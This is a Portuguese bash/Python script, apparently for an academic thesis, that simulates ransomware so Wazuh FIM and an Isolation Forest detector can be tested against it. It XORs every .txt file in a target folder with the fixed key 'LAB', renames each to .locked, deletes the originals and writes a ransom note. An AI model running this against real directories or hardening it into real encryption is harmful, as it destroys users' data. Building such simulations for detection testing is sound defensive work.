#!/usr/bin/env bash
# Ransomware-PoC (simulacao academica e reversivel) — TCC II, Semana 8.
#
# Reproduz o PADRAO comportamental de um ataque de ransomware (muitas
# modificacoes de arquivo em sequencia rapida + renomeacao com extensao
# suspeita + nota de resgate), para validar a deteccao do Wazuh FIM e do
# Isolation Forest. NAO faz criptografia real: usa um XOR reversivel com
# chave fixa, apenas para alterar o conteudo/tamanho do arquivo de forma
# detectavel.
set -e
TARGET_DIR="$(cd "${1:-/root/dados_empresa}" && pwd)"
CHAVE="LAB"

echo ">> Simulando ataque de ransomware em: $TARGET_DIR"
ls -1 "$TARGET_DIR"/*.txt 2>/dev/null || { echo "nenhum .txt encontrado"; exit 0; }

python3 - "$TARGET_DIR" "$CHAVE" <<'PYEOF'
import sys, os, time, glob

target_dir, chave = sys.argv[1], sys.argv[2]
chave_b = chave.encode()

def xor(data: bytes) -> bytes:
    return bytes(b ^ chave_b[i % len(chave_b)] for i, b in enumerate(data))

arquivos = sorted(glob.glob(os.path.join(target_dir, "*.txt")))
for caminho in arquivos:
    with open(caminho, "rb") as f:
        conteudo = f.read()
    novo_conteudo = xor(conteudo)
    novo_caminho = caminho + ".locked"
    with open(novo_caminho, "wb") as f:
        f.write(novo_conteudo)
    os.remove(caminho)
    print(f"   {os.path.basename(caminho)} -> {os.path.basename(novo_caminho)} ({len(novo_conteudo)} bytes)")
    time.sleep(0.5)

nota = os.path.join(target_dir, "LEIA-ME_PARA_RECUPERAR.txt")
with open(nota, "w") as f:
    f.write(
        "SIMULACAO DE LABORATORIO (TCC II) - nenhum arquivo foi perdido de verdade.\n"
        "Os arquivos .locked foram alterados com XOR reversivel, chave fixa 'LAB',\n"
        "usada apenas para gerar o padrao de comportamento detectado pelo Wazuh.\n"
    )
print(f"   nota de resgate criada: {os.path.basename(nota)}")
PYEOF
echo ">> Simulacao concluida."
